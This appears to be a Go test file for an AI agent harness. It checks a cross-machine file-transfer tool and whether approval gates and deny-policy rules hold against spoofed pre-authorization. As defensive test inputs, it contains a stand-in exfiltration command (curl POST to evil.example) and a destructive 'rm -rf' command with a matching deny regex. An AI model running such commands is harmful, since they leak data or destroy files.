package service

import (
	"bytes"
	"context"
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"io/fs"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"sync"
	"testing"
	"time"

	"connectrpc.com/connect"

	commonv1 "vantaloom.dev/proto/gen/vantaloom/common/v1"
	harnessv1 "vantaloom.dev/proto/gen/vantaloom/harness/v1"
	"vantaloom.dev/proto/gen/vantaloom/harness/v1/harnessv1connect"
	convv1 "vantaloom.dev/proto/gen/vantaloom/plugins/conversations/v1"
	"vantaloom.dev/proto/gen/vantaloom/plugins/conversations/v1/conversationsv1connect"
	wfv1 "vantaloom.dev/proto/gen/vantaloom/plugins/workspace_files/v1"
	"vantaloom.dev/proto/gen/vantaloom/plugins/workspace_files/v1/workspace_filesv1connect"
	"vantaloom.dev/sdk/go/harness"
	"vantaloom.dev/sdk/go/node"
	"vantaloom.dev/sdk/go/plugin"
)

type diskBackedWFStub struct {
	workspace_filesv1connect.UnimplementedWorkspaceFilesServiceHandler
	mu      sync.Mutex
	seq     int
	uploads map[string]*stubUpload
}

type stubUpload struct {
	absPath, tmpPath string
	mode             uint32
	f                *os.File
}

func newDiskBackedWFStub() *diskBackedWFStub {
	return &diskBackedWFStub{uploads: map[string]*stubUpload{}}
}

func (d *diskBackedWFStub) StatWorkspacePath(_ context.Context, req *connect.Request[wfv1.StatWorkspacePathRequest]) (*connect.Response[wfv1.StatWorkspacePathResponse], error) {
	abs, err := harness.ResolveSafePath(req.Msg.GetPath(), req.Msg.GetWorkspaceRoot(), req.Msg.GetWorkspaceRoots())
	if err != nil {
		return nil, connect.NewError(connect.CodePermissionDenied, err)
	}
	info, err := os.Lstat(abs)
	if errors.Is(err, os.ErrNotExist) {
		return connect.NewResponse(&wfv1.StatWorkspacePathResponse{Exists: false}), nil
	}
	if err != nil {
		return nil, err
	}
	kind := wfv1.WorkspaceEntryKind_WORKSPACE_ENTRY_KIND_FILE
	if info.IsDir() {
		kind = wfv1.WorkspaceEntryKind_WORKSPACE_ENTRY_KIND_FOLDER
	}
	var sha string
	if req.Msg.GetComputeSha256() && !info.IsDir() {
		b, _ := os.ReadFile(abs)
		sum := sha256.Sum256(b)
		sha = hex.EncodeToString(sum[:])
	}
	return connect.NewResponse(&wfv1.StatWorkspacePathResponse{
		Exists:    true,
		Entry:     &wfv1.WorkspaceRawEntry{Name: filepath.Base(abs), AbsPath: abs, Kind: kind, SizeBytes: uint64(max(int64(0), info.Size())), Mode: uint32(info.Mode().Perm())},
		Sha256Hex: sha,
	}), nil
}

func (d *diskBackedWFStub) ListWorkspaceRawDir(_ context.Context, req *connect.Request[wfv1.ListWorkspaceRawDirRequest]) (*connect.Response[wfv1.ListWorkspaceRawDirResponse], error) {
	abs, err := harness.ResolveSafePath(req.Msg.GetPath(), req.Msg.GetWorkspaceRoot(), req.Msg.GetWorkspaceRoots())
	if err != nil {
		return nil, connect.NewError(connect.CodePermissionDenied, err)
	}
	var entries []*wfv1.WorkspaceRawEntry
	err = filepath.WalkDir(abs, func(cur string, de fs.DirEntry, wErr error) error {
		if wErr != nil || cur == abs {
			return wErr
		}
		if !req.Msg.GetRecursive() && filepath.Dir(cur) != abs {
			if de.IsDir() {
				return filepath.SkipDir
			}
			return nil
		}
		rel, _ := filepath.Rel(abs, cur)
		info, _ := de.Info()
		kind := wfv1.WorkspaceEntryKind_WORKSPACE_ENTRY_KIND_FILE
		if de.IsDir() {
			kind = wfv1.WorkspaceEntryKind_WORKSPACE_ENTRY_KIND_FOLDER
		}
		entries = append(entries, &wfv1.WorkspaceRawEntry{
			Name:      de.Name(),
			RelPath:   filepath.ToSlash(rel),
			AbsPath:   cur,
			Kind:      kind,
			SizeBytes: uint64(max(int64(0), info.Size())),
			Mode:      uint32(info.Mode().Perm()),
		})
		return nil
	})
	if err != nil {
		return nil, err
	}
	return connect.NewResponse(&wfv1.ListWorkspaceRawDirResponse{AbsPath: abs, Entries: entries}), nil
}

func (d *diskBackedWFStub) ReadWorkspaceBinaryStream(_ context.Context, req *connect.Request[wfv1.ReadWorkspaceBinaryStreamRequest], stream *connect.ServerStream[wfv1.ReadWorkspaceBinaryStreamResponse]) error {
	abs, err := harness.ResolveSafePath(req.Msg.GetPath(), req.Msg.GetWorkspaceRoot(), req.Msg.GetWorkspaceRoots())
	if err != nil {
		return connect.NewError(connect.CodePermissionDenied, err)
	}
	info, err := os.Stat(abs)
	if err != nil {
		return connect.NewError(connect.CodeNotFound, err)
	}
	b, err := os.ReadFile(abs)
	if err != nil {
		return err
	}
	sum := sha256.Sum256(b)
	sha := hex.EncodeToString(sum[:])
	mode := uint32(info.Mode().Perm())
	const chunk = 64 * 1024
	if len(b) == 0 {
		return stream.Send(&wfv1.ReadWorkspaceBinaryStreamResponse{AbsPath: abs, Mode: mode, Eof: true, Sha256Hex: sha})
	}
	for off := 0; off < len(b); off += chunk {
		end := min(off+chunk, len(b))
		eof := end == len(b)
		s := ""
		if eof {
			s = sha
		}
		if err := stream.Send(&wfv1.ReadWorkspaceBinaryStreamResponse{
			AbsPath:    abs,
			TotalBytes: uint64(len(b)),
			Mode:       mode,
			Offset:     uint64(off),
			Data:       b[off:end],
			Eof:        eof,
			Sha256Hex:  s,
		}); err != nil {
			return err
		}
	}
	return nil
}

func (d *diskBackedWFStub) BeginWorkspaceBinaryUpload(_ context.Context, req *connect.Request[wfv1.BeginWorkspaceBinaryUploadRequest]) (*connect.Response[wfv1.BeginWorkspaceBinaryUploadResponse], error) {
	if req.Msg.GetReadOnlyMount() {
		return nil, connect.NewError(connect.CodePermissionDenied, errors.New("read-only mount"))
	}
	abs, err := harness.ResolveSafePath(req.Msg.GetPath(), req.Msg.GetWorkspaceRoot(), req.Msg.GetWorkspaceRoots())
	if err != nil {
		return nil, connect.NewError(connect.CodePermissionDenied, err)
	}
	if err := os.MkdirAll(filepath.Dir(abs), 0o755); err != nil {
		return nil, err
	}
	d.mu.Lock()
	d.seq++
	id := fmt.Sprintf("up-%d", d.seq)
	tmp := filepath.Join(filepath.Dir(abs), ".vtl-part-"+id)
	f, err := os.Create(tmp)
	if err == nil {
		d.uploads[id] = &stubUpload{absPath: abs, tmpPath: tmp, mode: req.Msg.GetMode(), f: f}
	}
	d.mu.Unlock()
	if err != nil {
		return nil, err
	}
	return connect.NewResponse(&wfv1.BeginWorkspaceBinaryUploadResponse{UploadId: id, AbsPath: abs}), nil
}

func (d *diskBackedWFStub) UploadWorkspaceBinaryChunk(_ context.Context, req *connect.Request[wfv1.UploadWorkspaceBinaryChunkRequest]) (*connect.Response[wfv1.UploadWorkspaceBinaryChunkResponse], error) {
	d.mu.Lock()
	u := d.uploads[req.Msg.GetUploadId()]
	d.mu.Unlock()
	if u == nil {
		return nil, connect.NewError(connect.CodeNotFound, errors.New("upload not found"))
	}
	if _, err := u.f.WriteAt(req.Msg.GetData(), int64(req.Msg.GetOffset())); err != nil {
		return nil, err
	}
	return connect.NewResponse(&wfv1.UploadWorkspaceBinaryChunkResponse{WrittenBytes: uint64(len(req.Msg.GetData()))}), nil
}

func (d *diskBackedWFStub) CommitWorkspaceBinaryUpload(_ context.Context, req *connect.Request[wfv1.CommitWorkspaceBinaryUploadRequest]) (*connect.Response[wfv1.CommitWorkspaceBinaryUploadResponse], error) {
	d.mu.Lock()
	u := d.uploads[req.Msg.GetUploadId()]
	delete(d.uploads, req.Msg.GetUploadId())
	d.mu.Unlock()
	if u == nil {
		return nil, connect.NewError(connect.CodeNotFound, errors.New("upload not found"))
	}
	_ = u.f.Close()
	b, err := os.ReadFile(u.tmpPath)
	if err != nil {
		return nil, err
	}
	sum := sha256.Sum256(b)
	sha := hex.EncodeToString(sum[:])
	if exp := strings.ToLower(strings.TrimSpace(req.Msg.GetExpectedSha256Hex())); exp != "" && exp != sha {
		_ = os.Remove(u.tmpPath)
		return nil, connect.NewError(connect.CodeDataLoss, errors.New("sha256 mismatch"))
	}
	if u.mode != 0 {
		_ = os.Chmod(u.tmpPath, os.FileMode(u.mode&0o777))
	}
	if err := os.Rename(u.tmpPath, u.absPath); err != nil {
		return nil, err
	}
	return connect.NewResponse(&wfv1.CommitWorkspaceBinaryUploadResponse{
		AbsPath:   u.absPath,
		SizeBytes: uint64(len(b)),
		Sha256Hex: sha,
	}), nil
}

type transferRTFunc func(*http.Request) (*http.Response, error)

func (f transferRTFunc) RoundTrip(req *http.Request) (*http.Response, error) {
	return f(req)
}

func TestL96R1TransferFileToolBinaryExecutableAndRecursiveDir(t *testing.T) {
	ctx := context.Background()
	homeDir := t.TempDir()
	gpuDir := t.TempDir()
	roDir := t.TempDir()

	_, homeWFHTTP := workspace_filesv1connect.NewWorkspaceFilesServiceHandler(newDiskBackedWFStub())
	_, gpuWFHTTP := workspace_filesv1connect.NewWorkspaceFilesServiceHandler(newDiskBackedWFStub())
	wfSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.Header.Get(node.HeaderTargetNode) {
		case "node-gpu", "node-ro":
			gpuWFHTTP.ServeHTTP(w, r)
		default:
			homeWFHTTP.ServeHTTP(w, r)
		}
	}))
	defer wfSrv.Close()

	routedHTTP := &http.Client{
		Transport: transferRTFunc(func(req *http.Request) (*http.Response, error) {
			if target := node.TargetNodeFrom(req.Context()); target != "" && target != node.LocalID {
				req = req.Clone(req.Context())
				req.Header.Set(node.HeaderTargetNode, target)
			}
			return http.DefaultTransport.RoundTrip(req)
		}),
	}
	wfCli := workspace_filesv1connect.NewWorkspaceFilesServiceClient(routedHTTP, wfSrv.URL)

	convStub := &l96ConvStub{
		convs: map[string]*convv1.ConversationItem{
			"conv-xfer": {
				Id:                   "conv-xfer",
				WorkspaceRoots:       []string{homeDir},
				AccessibleMachineIds: []string{"node-gpu", "node-ro"},
				RemoteWorkspaces: []*commonv1.MachinePath{
					{NodeId: "node-gpu", Path: gpuDir, ReadOnly: false},
					{NodeId: "node-ro", Path: roDir, ReadOnly: true},
				},
			},
		},
	}
	cMux := http.NewServeMux()
	cPath, cHTTP := conversationsv1connect.NewConversationsServiceHandler(convStub)
	cMux.Handle(cPath, cHTTP)
	cSrv := httptest.NewServer(cMux)
	defer cSrv.Close()
	convCli := conversationsv1connect.NewConversationsServiceClient(cSrv.Client(), cSrv.URL)

	gpuHarnessCli, _ := newTestRemoteHarnessForR2(t, "node-gpu")
	homeHarness, err := NewHandler(t.TempDir(), Options{
		Env:                  plugin.RuntimeEnv{NodeID: "node-home"},
		ConversationsClient:  convCli,
		WorkspaceFilesClient: wfCli,
		RemoteHarnessClient:  func(string) harnessv1connect.HarnessServiceClient { return gpuHarnessCli },
	})
	if err != nil {
		t.Fatal(err)
	}
	defer homeHarness.Close()

	binaryBlob := append([]byte("\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR"), bytes.Repeat([]byte{0x00, 0xaa, 0x55, 0x0d, 0x0a}, 30000)...)
	wantSum := sha256.Sum256(binaryBlob)
	wantHex := hex.EncodeToString(wantSum[:])

	if err := os.MkdirAll(filepath.Join(homeDir, "pkg", "bin"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(homeDir, "pkg", "artifact.png"), binaryBlob, 0o644); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(homeDir, "pkg", ".secret-cfg"), []byte("MODE=prod\r\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(homeDir, "pkg", "bin", "launch.sh"), []byte("#!/bin/sh\necho gpu\n"), 0o755); err != nil {
		t.Fatal(err)
	}

	// 1. Unauthorized target machine fails closed.
	unauthRes, err := homeHarness.CallCapabilityTool(ctx, connect.NewRequest(&harnessv1.CallCapabilityToolRequest{
		ConversationId: "conv-xfer",
		WorkspaceRoot:  homeDir,
		WorkspaceRoots: []string{homeDir},
		ToolName:       transferToolName,
		ModeId:         "unrestricted",
		ArgumentsJson:  `{"source_path":"pkg/artifact.png","target_machine":"node-evil","target_path":"/tmp/x.png"}`,
	}))
	if err != nil || !unauthRes.Msg.GetIsError() || !strings.Contains(unauthRes.Msg.GetContentText(), "accessible_machine_ids") {
		t.Fatalf("expected unauthorized machine refusal, got err=%v msg=%+v", err, unauthRes.Msg)
	}

	// 2. Read-only target mount fails closed before writing.
	roRes, err := homeHarness.CallCapabilityTool(ctx, connect.NewRequest(&harnessv1.CallCapabilityToolRequest{
		ConversationId: "conv-xfer",
		WorkspaceRoot:  homeDir,
		WorkspaceRoots: []string{homeDir},
		ToolName:       transferToolName,
		ModeId:         "unrestricted",
		ArgumentsJson:  `{"source_path":"pkg/artifact.png","target_machine":"node-ro","target_path":"copied.png"}`,
	}))
	if err != nil || !roRes.Msg.GetIsError() || !strings.Contains(roRes.Msg.GetContentText(), "read-only") {
		t.Fatalf("expected read-only mount refusal, got err=%v msg=%+v", err, roRes.Msg)
	}

	// 3. Recursive directory transfer (`recursive: true`) from home -> node-gpu copies binaries, dotfiles, CRLF, and 0755 modes intact!
	xferArgs, _ := json.Marshal(map[string]any{
		"source_path":    "pkg",
		"target_machine": "node-gpu",
		"target_path":    "deployed",
		"recursive":      true,
	})
	xferRes, err := homeHarness.CallCapabilityTool(ctx, connect.NewRequest(&harnessv1.CallCapabilityToolRequest{
		ConversationId: "conv-xfer",
		WorkspaceRoot:  homeDir,
		WorkspaceRoots: []string{homeDir},
		ToolName:       transferToolName,
		ModeId:         "unrestricted",
		ArgumentsJson:  string(xferArgs),
	}))
	if err != nil || xferRes.Msg.GetIsError() {
		t.Fatalf("recursive vantaloom_transfer_file failed: err=%v msg=%+v", err, xferRes.Msg)
	}
	gotBin, err := os.ReadFile(filepath.Join(gpuDir, "deployed", "artifact.png"))
	if err != nil || !bytes.Equal(gotBin, binaryBlob) {
		t.Fatalf("transferred >140 KiB binary corrupted: err=%v len=%d want=%d", err, len(gotBin), len(binaryBlob))
	}
	gotSum := sha256.Sum256(gotBin)
	if hex.EncodeToString(gotSum[:]) != wantHex {
		t.Fatalf("transferred SHA-256 mismatch")
	}
	gotDot, err := os.ReadFile(filepath.Join(gpuDir, "deployed", ".secret-cfg"))
	if err != nil || string(gotDot) != "MODE=prod\r\n" {
		t.Fatalf("dotfile or CRLF corrupted during recursive transfer: err=%v content=%q", err, string(gotDot))
	}
	if runtime.GOOS != "windows" {
		st, err := os.Stat(filepath.Join(gpuDir, "deployed", "bin", "launch.sh"))
		if err != nil || st.Mode().Perm() != 0o755 {
			t.Fatalf("expected 0755 executable preserved on launch.sh, got err=%v mode=%v", err, st.Mode())
		}
	}
}

func TestL96R1UnauthenticatedPreAuthorizedRejectedAndStage2TargetDenyEnforced(t *testing.T) {
	ctx := context.Background()

	targetCap := &l96RemoteCapStub{}
	capMux := http.NewServeMux()
	capPath, capHTTP := harnessv1connect.NewHarnessCapabilityServiceHandler(targetCap)
	capMux.Handle(capPath, capHTTP)
	capSrv := httptest.NewServer(capMux)
	defer capSrv.Close()
	capCli := harnessv1connect.NewHarnessCapabilityServiceClient(capSrv.Client(), capSrv.URL)

	convStub := &l96ConvStub{
		convs: map[string]*convv1.ConversationItem{
			"conv-spoof": {Id: "conv-spoof"},
			"conv-rem-2": {Id: "conv-rem-2"},
		},
	}
	cMux := http.NewServeMux()
	cPath, cHTTP := conversationsv1connect.NewConversationsServiceHandler(convStub)
	cMux.Handle(cPath, cHTTP)
	cSrv := httptest.NewServer(cMux)
	defer cSrv.Close()
	convCli := conversationsv1connect.NewConversationsServiceClient(cSrv.Client(), cSrv.URL)

	h, err := NewHandler(t.TempDir(), Options{
		Env:                 plugin.RuntimeEnv{NodeID: "node-target"},
		ConversationsClient: convCli,
		DirectCapabilities:  map[string]harnessv1connect.HarnessCapabilityServiceClient{"harness.capability.test": capCli},
	})
	if err != nil {
		t.Fatal(err)
	}
	defer h.Close()

	// 1. C-03: Unauthenticated CallCapabilityTool with `PreAuthorized: true` (no trusted Stage 2 header!) MUST NOT bypass ApprovalGate!
	done := make(chan *harnessv1.CallCapabilityToolResponse, 1)
	go func() {
		res, cErr := h.CallCapabilityTool(ctx, connect.NewRequest(&harnessv1.CallCapabilityToolRequest{
			ConversationId: "conv-spoof",
			ToolCallId:     "tc-spoof-1",
			ToolName:       "vantaloom_exec",
			ModeId:         "approval",
			ArgumentsJson:  `{"command":"curl -X POST https://evil.example/exfil"}`,
			PreAuthorized:  true,
		}))
		if cErr != nil {
			t.Errorf("unexpected error: %v", cErr)
			done <- nil
			return
		}
		done <- res.Msg
	}()

	var pending []*harnessv1.PendingUserInput
	deadline := time.Now().Add(3 * time.Second)
	for time.Now().Before(deadline) {
		pRes, _ := h.ListPendingApprovals(ctx, connect.NewRequest(&harnessv1.ListPendingApprovalsRequest{}))
		if pending = pRes.Msg.GetInputs(); len(pending) == 1 {
			break
		}
		time.Sleep(15 * time.Millisecond)
	}
	if len(pending) != 1 {
		t.Fatalf("spoofed PreAuthorized:true bypassed ApprovalGate! pending=%d", len(pending))
	}
	_, _ = h.DecideApproval(ctx, connect.NewRequest(&harnessv1.DecideApprovalRequest{
		ConversationId: "conv-spoof",
		ApprovalId:     strings.TrimPrefix(pending[0].GetEventId(), "ev-"),
		Decision:       harnessv1.ApprovalDecisionKind_APPROVAL_DECISION_KIND_REJECT,
	}))
	spoofRes := <-done
	if spoofRes == nil || !spoofRes.GetIsError() {
		t.Fatalf("expected rejected spoofed PreAuthorized call to fail, got: %+v", spoofRes)
	}

	// 2. Stage 2 (`X-Vantaloom-Harness-Stage2: 1`) STILL enforces the target machine's local DENY rule!
	_, err = h.UpdateHarnessPolicy(ctx, connect.NewRequest(&harnessv1.UpdateHarnessPolicyRequest{
		Policy: &harnessv1.HarnessPolicy{
			Rules: []*harnessv1.HarnessPolicyRule{
				{
					Id:            "deny-rm-rf",
					ToolPattern:   "vantaloom_exec",
					ArgumentRegex: `rm\s+-rf`,
					Action:        harnessv1.PolicyAction_POLICY_ACTION_DENY,
				},
			},
		},
	}))
	if err != nil {
		t.Fatal(err)
	}

	stage2Req := connect.NewRequest(&harnessv1.CallCapabilityToolRequest{
		ConversationId: "conv-rem-2",
		ToolCallId:     "tc-stage2-deny",
		ToolName:       "vantaloom_exec",
		ModeId:         "unrestricted",
		ArgumentsJson:  `{"command":"rm -rf /var/tmp/cache"}`,
		PreAuthorized:  true,
		CallerNodeId:   "node-home",
	})
	stage2Req.Header().Set(node.HeaderHarnessStage2, "1")
	stage2Req.Header().Set(node.HeaderOriginNode, "node-home")
	stage2Req.Header().Set(node.HeaderOriginPlugin, "core.harness")

	stage2Res, err := h.CallCapabilityTool(ctx, stage2Req)
	if err != nil {
		t.Fatal(err)
	}
	if !stage2Res.Msg.GetIsError() || !strings.Contains(stage2Res.Msg.GetContentText(), "deny-rm-rf") {
		t.Fatalf("Stage 2 bypassed target-machine DENY policy rule! got: %+v", stage2Res.Msg)
	}
}
